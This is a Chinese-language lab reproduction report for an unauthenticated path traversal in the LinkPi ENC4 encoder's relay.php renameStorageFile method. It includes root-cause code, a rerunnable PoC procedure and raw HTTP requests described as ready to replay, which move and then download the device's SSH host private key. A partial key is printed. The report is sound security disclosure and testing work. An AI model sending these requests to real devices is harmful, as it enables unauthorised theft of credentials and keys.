# VULN-relay-renamestorage-oldname-traversal —— LinkPi ENC4（HI3531DV200）20260930 `/link/relay.php` → `Link\Ctx\Root::renameStorageFile` 未认证 `oldName` 路径穿越（任意文件移入 `/root/usb` → `/files/` 未认证读回，泄露设备 SSH 主机私钥 `/usr/local/etc/ssh_host_rsa_key`）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC4（HiSilicon HI3531DV200，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:e4e803943288a47cfc74af346fc48ebffe11ad0d9fd267d48686d3cf87d7a462`）
- 发现来源：本轮补齐（同批次 ENC1/ENC2/ENC2V2/ENC9 已交付同一条目；`link/webflex/link/ctx/root.php`
  在 ENC4 与这些机型逐字节一致，sha256 `b7dd64c49c2d69f2f4a664abe43a760bc244203b4d2869d189dbc8a0934bfc0f`）
- 漏洞组件：
  - 入口：`/link/webflex/link/relay.php`（未认证反射派发器，把请求 JSON 的 `url` 派发到任意
    `Link\Ctx\*` 方法、`data` 作为唯一参数）
  - sink：`/link/webflex/link/ctx/root.php` 的 `Link\Ctx\Root::renameStorageFile()`（第 293–312 行）
- 根因：`renameStorageFile()` 对 `dir` 走 `resolveUsbPath()`（拒绝 `..`），对 `newName` 检查
  `/`、`\`、`..`，却把 **`oldName` 原样拼进路径**：

  ```php
  $dir     = $this->resolveUsbPath($param['dir']);   // 拒绝 '..'
  $oldName = $param['oldName'];                       // ← 无任何校验
  $newName = $param['newName'];                       // 拒绝 '/', '\', '..'
  $oldPath = $dir . '/' . $oldName;                   // /root/usb/../../usr/local/etc/ssh_host_rsa_key
  $newPath = $dir . '/' . $newName;
  if (!file_exists($oldPath)) ...
  if (!rename($oldPath, $newPath)) ...
  ```

  `oldName` 里的 `../../` 逃出 `/root/usb`，`rename()` 以 **root**（php-fpm `-R`）把任意文件
  搬进 `/root/usb/`；nginx 的 `location /files/ { alias /root/usb/; autoindex on; }`
  又把该目录**未认证**地挂到 Web 端口 80 上。于是「移动」即「读取」：任何 root 可读的文件
  （本机型实测 `/usr/local/etc/ssh_host_rsa_key`）都能一步搬出来再读走。
- 触发：未认证 `POST /link/relay.php`，JSON body
  `{"url":"root/renameStorageFile","data":{"dir":"","oldName":"../../usr/local/etc/ssh_host_rsa_key","newName":"<probe>.key"}}`
- 可观察现象（对照 → 触发，本次实测）：
  - 对照 1：`GET /dashboard.php` → **302** `/login.php`（Web UI 有会话门）
  - 对照 2：触发前 `GET /files/rn_e01b82f2.key` → **404**
  - 对照 3：同方法把 `..` 放进 `dir` → `{"status":"error","msg":"参数错误"}`（守卫存在）
  - 对照 4：同方法用不存在的 `oldName` → `{"status":"error","msg":"文件不存在"}`
  - 触发：`oldName="../../usr/local/etc/ssh_host_rsa_key"` → **200** `{"status":"success","msg":"重命名成功"}`
  - 读回：`GET /files/rn_e01b82f2.key` → **200**，`-----BEGIN RSA PRIVATE KEY-----`
    `MIIEpAIBAAKCAQEAnm7/c99o4B3j…`（1679 字节，固件里 `/usr/local/etc/ssh_host_rsa_key`
    为 0600 root-only，是设备的 SSH 主机身份私钥）
  - 读回：`GET /files/`（autoindex JSON）列出 `rn_e01b82f2.key`（size 1679）
  - 对照 5：触发后 `GET /dashboard.php` → 仍 302（Web 层其余功能不受影响）
- 证据：`evidence/VULN-relay-renamestorage-oldname-traversal.pcap`（102 帧，sha256
  `708c91c8223e039b36006eccfd06b0b85897264bc3dfae67fe41c38411c3a72c`）、
  `poc/VULN-relay-renamestorage-oldname-traversal.py`、本报告
- 估计严重度：CWE-22（路径穿越）/ CWE-23（相对路径穿越）→ 未认证任意文件读取 + 移动，
  CVSS 3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N` = **8.2**
  （C:H = 可读取 root-only 私钥/口令材料；I:L = 原文件被搬离原位置；不依赖会话）

## 2. 前置条件与边界

- 需要的配置：**无**（出厂 `service.json` php/nginx 默认开启；`/root/usb` 目录由
  `init/filesystem.sh` 建，nginx `/files/` alias 默认存在）。本实验容器入口 `/entry.sh`
  同样 `mkdir -p /root/usb`。
- 触发条件：能访问 Web 端口 80；`relay.php` 在 web root 下，nginx `location ~\.php$` 可达。
- 不需要：不需要会话、不需要 Digest、不需要任何凭据、不需要 U 盘插入。
- 影响边界：
  - **读**：把目标文件搬进 `/root/usb` 后经 `/files/<name>` 直接下载（本报告用
    `/usr/local/etc/ssh_host_rsa_key` 实证）。
  - **移**：被搬走的文件离开原位置（同一 `rename()`），因此 `I:L`；用本方法**无法**还原
    （`newName` 禁止 `/` 与 `..`，还原需要另一条路径）。
  - 不能直接写入 webroot：`$newPath` 永远是 `$dir ./ $newName`，`$dir` 被 `resolveUsbPath()`
    固定在 `/root/usb`，`newName` 又禁止 `/`、`..`。因此本条目**不是** RCE 链；它与
    `VULN-relay-updaterecordfilesname-traversal-rce`（`updateRecordFilesName` 的 `newName`
    穿越把目录移进 webroot 得 RCE）是**同文件不同方法、不同方向**的两个缺陷。
- 本机型取舍：ENC4（HI3531DV200）rootfs 没有 `/root/.ssh/id_rsa`（`/root/.ssh` 目录不存在），
  因此触发用本机型实际存在的 root-only 私钥 `/usr/local/etc/ssh_host_rsa_key`（0600 root）。
- 本轮实测只在一次性实验室容器内进行（每次 `docker run` 新容器；被搬走的私钥随容器销毁），
  未在真机上复现。
- 未测：把 `/root/.ash_history`、`/var/spool/cron/crontabs/root` 等其它 root-only 文件搬出
  （同一原语，不重复取证）；真机上的 USB 挂载点行为（容器里 `/root/usb` 为本地目录）。

## 3. 复现环境

- 固件/镜像（ENC4 HI3531DV200 20260930）：
  - 固件 zip `rootfs-enc4-20260930.zip`（125,631,032 字节）sha256
    `6f6cc6eaaab4433c940123fa163f5dbd9e4b950f8c53375d0d5647a9bb530920`；
    `rootfs.ext4`（Android sparse ext4）sha256
    `1a22f33b468f9a899e0994ec95dc1ac4293af7dfaaac36bc81664337cd8ef96d`；
    sparse→raw 后 1,048,576,000 字节 sha256
    `da6388fabe1755bf89d4ff5ad96570cb7a2b3d96d97997f2efcf8278a15bdcc5`；
    解包 `debugfs -R "rdump /" <raw> <dir>`（e2fsprogs 1.47.4）
  - 镜像 `linkpi-enc4:20260930`，digest `sha256:e4e803943288a47cfc74af346fc48ebffe11ad0d9fd267d48686d3cf87d7a462`
  - `FROM scratch`，根为厂商 rootfs 原样；ARM aarch64（glibc 2.29）；nginx/php-fpm 经
    `qemu-aarch64-static` 运行。`docker run -itdP` 只发布 80/tcp；nginx/1.22.1 + flv 1.2.4、
    PHP/8.0.28、php-fpm `-R`（root）
- 源码要点（固件原始文件，未修改）：
  - `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`：反射调用
    `Link\Ctx\*`，无 `session.php` include
  - `link/webflex/link/ctx/root.php`（sha256 `b7dd64c49c2d69f2f4a664abe43a760bc244203b4d2869d189dbc8a0934bfc0f`）
    第 227–235 行 `resolveUsbPath()`（拒绝 `..`）；同文件第 293–312 行 `renameStorageFile()`
    （`oldName` 无校验，第 303 行拼 `$dir.'/'.$oldName`）
  - nginx `web.conf`：`location /files/ { alias /root/usb/; autoindex on; autoindex_format json; }`
  - 镜像内 `/usr/local/etc/ssh_host_rsa_key` 为 0600 root-only 的 1679 字节 RSA 私钥
    （`BEGIN RSA PRIVATE KEY`）

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc4_h3v2_20260930 linkpi-enc4:20260930
PORT=$(docker port linkpi_enc4_h3v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-renamestorage-oldname-traversal.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-renamestorage-oldname-traversal \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的 8 个请求（均带 `X-Repro-Nonce`；`frames` 为 PCAP 帧号）：

| # | 帧 | 方法/路径 | 结果 |
|---|---|---|---|
| 1 | 5 | `GET /dashboard.php` | 302 `/login.php`（对照：会话门存在） |
| 2 | 17 | `GET /files/rn_e01b82f2.key` | 404（对照：触发前不存在） |
| 3 | 30 | `POST /link/relay.php` `root/renameStorageFile`，`dir="../.."` | 200 `{"status":"error","msg":"参数错误"}`（对照：`dir` 的守卫有效） |
| 4 | 44 | `POST /link/relay.php` `root/renameStorageFile`，`oldName="no_such_<hex>"` | 200 `{"status":"error","msg":"文件不存在"}`（对照） |
| 5 | 58 | `POST /link/relay.php` `root/renameStorageFile`，`oldName="../../usr/local/etc/ssh_host_rsa_key"` | 200 `{"status":"success","msg":"重命名成功"}`（触发） |
| 6 | 71 | `GET /files/rn_e01b82f2.key` | 200 `-----BEGIN RSA PRIVATE KEY-----`（读回） |
| 7 | 83 | `GET /files/` | 200，JSON 列表含 `rn_e01b82f2.key`（读回） |
| 8 | 95 | `GET /dashboard.php` | 仍 302（对照：Web 层未受影响） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b155dcaa5ce559cdad64ae5f
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=35649df597bafe563ade8c2013a04657; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /files/rn_e01b82f2.key` → 404

```http
GET /files/rn_e01b82f2.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b155dcaa5ce559cdad64ae5f
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>

```

### 第 3 步：对照：同方法把 `..` 放进 `dir` → 拒绝（`resolveUsbPath` 守卫存在）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 134
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b155dcaa5ce559cdad64ae5f
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "../..", "oldName": "usr/local/etc/ssh_host_rsa_key", "newName": "rn_e01b82f2.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=18ff02705fc61e2fa4685dbe7857d0b0; path=/

{
    "data": "",
    "status": "error",
    "msg": "参数错误"
}
```

### 第 4 步：对照：不存在的 `oldName` → 文件不存在

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 115
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b155dcaa5ce559cdad64ae5f
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "", "oldName": "no_such_f6311f82", "newName": "rn_e01b82f2.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=97bcc3039dc6fa2f0e2bd29d12b7c7fc; path=/

{
    "data": "",
    "status": "error",
    "msg": "文件不存在"
}
```

### 第 5 步：触发：未认证 `POST /link/relay.php` → `root/renameStorageFile`，`oldName=../../usr/local/etc/ssh_host_rsa_key`（穿越）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 135
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b155dcaa5ce559cdad64ae5f
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "", "oldName": "../../usr/local/etc/ssh_host_rsa_key", "newName": "rn_e01b82f2.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=079d3f7e824845ee2d7fcd4af590a814; path=/

{
    "data": "",
    "status": "success",
    "msg": "重命名成功"
}
```

### 第 6 步：读回：`GET /files/rn_e01b82f2.key` → 200，设备 SSH 主机私钥

```http
GET /files/rn_e01b82f2.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b155dcaa5ce559cdad64ae5f
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

-----BEGIN RSA PRIVATE KEY-----
MIIEpAIBAAKCAQEAnm7/c99o4B3jN5nzPCVn8+A11+d2zKurCeUIqLRgiqZPxVcJ
JGjwWtbQg69nHG3oZwHGQwqGiboN7EZLkqYEI6VZX9rin62pTHn7O1Zg/QGZqcKN
tN6FlRDFjbOvN2cLG5MIYCjZZwwUCLeHZyOEDZ6A3+OSXscl9TEiJmg+atlB72/S
Z5AGOro7hRpm4N61UYn19vmyaDg7d6IPDjt+lLZ5O5v9zznbJVybeaW5ZnkkZ5ND
R5VG3jf0oplBiOBsFRj1yVjuYyKZ…
```

### 第 7 步：读回：`GET /files/`（autoindex）已列出 `rn_e01b82f2.key`

```http
GET /files/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b155dcaa5ce559cdad64ae5f
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
{ "name":"rn_e01b82f2.key", "type":"file", "mtime":"Sun, 23 Jun 2019 02:19:35 GMT", "size":1679 }
]
```

### 第 8 步：对照：触发后 `GET /dashboard.php` → 仍 302（Web 层不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b155dcaa5ce559cdad64ae5f
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=e8f4904f00d46a0accf61836b1e08c20; path=/
Location: /login.php
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-relay-renamestorage-oldname-traversal.pcap`：**102 帧**；sha256
  `708c91c8223e039b36006eccfd06b0b85897264bc3dfae67fe41c38411c3a72c`
- nonce：`RV-b155dcaa5ce559cdad64ae5f`（`MANIFEST.json` 同名；PCAP 原始字节出现 **8** 次，
  即 8 个请求的 `X-Repro-Nonce` 头，证明抓包来自本次运行）
- 抓包：iface `lo0`，filter `tcp port 58016`（宿主发布端口）；时间窗
  2026-12-20T03:44:44Z – 2026-12-20T03:44:46Z；`evidence/MAP.tsv` 已登记
- `tshark -Y http` 复核：8 个 HTTP 请求（帧 5/17/30/44/58/71/83/95）、8 个响应
  （帧 7(302)/19(404)/33(200)/47(200)/61(200)/73(200)/85(200)/97(302)），全部成对（逐条报文见上节）

### 5.2 关键响应（摘录）

- 触发响应：`{"data": "", "status": "success", "msg": "重命名成功"}`
- 读回响应（`GET /files/rn_e01b82f2.key`）：`-----BEGIN RSA PRIVATE KEY-----`
  `MIIEpAIBAAKCAQEAnm7/c99o4B3j…`（完整 1679 字节私钥由 `/files/` 原样返回）
- 对照响应（`dir` 带 `..`）：`{"data": "", "status": "error", "msg": "参数错误"}`
- 对照响应（`oldName` 不存在）：`{"data": "", "status": "error", "msg": "文件不存在"}`

## 6. 对照与判定标准

| 步骤 | 内容 | 期望 | 实测 |
|---|---|---|---|
| 对照 1 | 未登录 `GET /dashboard.php` | 302 `/login.php` | 302 `/login.php` |
| 对照 2 | 触发前 `GET /files/<probe>.key` | 404 | 404 |
| 对照 3 | `dir` 带 `..` 调 `renameStorageFile` | 拒绝 | 200 `status=error msg=参数错误` |
| 对照 4 | 不存在的 `oldName` | 拒绝 | 200 `status=error msg=文件不存在` |
| 触发 | `oldName="../../usr/local/etc/ssh_host_rsa_key"` | 成功 | 200 `status=success msg=重命名成功` |
| 读回 1 | `GET /files/<probe>.key` | 200 + 私钥内容 | 200 + `BEGIN RSA PRIVATE KEY` |
| 读回 2 | `GET /files/` 列表 | 含 `<probe>.key` | 含 `rn_e01b82f2.key`（1679 字节） |
| 对照 5 | 触发后 `GET /dashboard.php` | 仍 302 | 302 |

判定：**PASS**（对照组把「`dir` 校验有效」与「`oldName` 未校验」的差异单独钉住；
`GET /dashboard.php` 的 302 证明整个链条未认证）。

## 7. 没测 / 未成功的部分（如实边界）

- 未测真机（容器内 `/root/usb` 是本地目录，真机上是挂载的 U 盘或本地分区）。
- 未测把 `/var/spool/cron/crontabs/root`、`/etc/openvpn/*.key` 等其它 root-only 文件搬出
  （同一原语，未重复取证）；本机型没有 `/root/.ssh/id_rsa`，该路径未测。
- 未能用本方法把文件**还原**回原位置（`newName` 禁止 `/` 与 `..`）；实验室容器一次性销毁，
  未评估在真机上搬走 `/usr/local/etc/ssh_host_rsa_key` 对 SSH 主机身份的实际影响。
- 未评估「移动目录」的情形（`rename()` 对目录同样生效，例如把 `/link/webflex` 整目录搬走
  属破坏性测试，本轮未做）。
- 未做来源地址（`REMOTE_ADDR`）取证：该接口不返回客户端地址；pcap 显示请求经 Docker 发布
  端口进入容器（宿主侧 `127.0.0.1:<port>`）。
- **扩展检索**：本轮是跨机型补齐已交付条目的轮次，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。

## 8. 参考

- 同条目已交付机型：`/Users/xuan/SEC/chat/linkpi_enc9_20260930/REPORT-VULN-relay-renamestorage-oldname-traversal.md`、
  `/Users/xuan/SEC/chat/linkpi_enc2v2_ss528_20260930/REPORT-VULN-relay-renamestorage-oldname-traversal.md`
- 同入口的其它 `Link\Ctx\Root` 缺陷：`VULN-relay-updaterecordfilesname-traversal-rce`
  （`updateRecordFilesName` 的 `newName` 穿越 → 目录移入 webroot → RCE）、
  `VULN-relay-ctx-cmdinj-multi`（`Root::delRecordFile` / `changeFacType` / `setColorMode` 等命令注入）。
- 固件原始文件：`link/webflex/link/ctx/root.php`
  （sha256 `b7dd64c49c2d69f2f4a664abe43a760bc244203b4d2869d189dbc8a0934bfc0f`）、
  `link/webflex/link/relay.php`、`usr/nginx/conf/web.conf`。
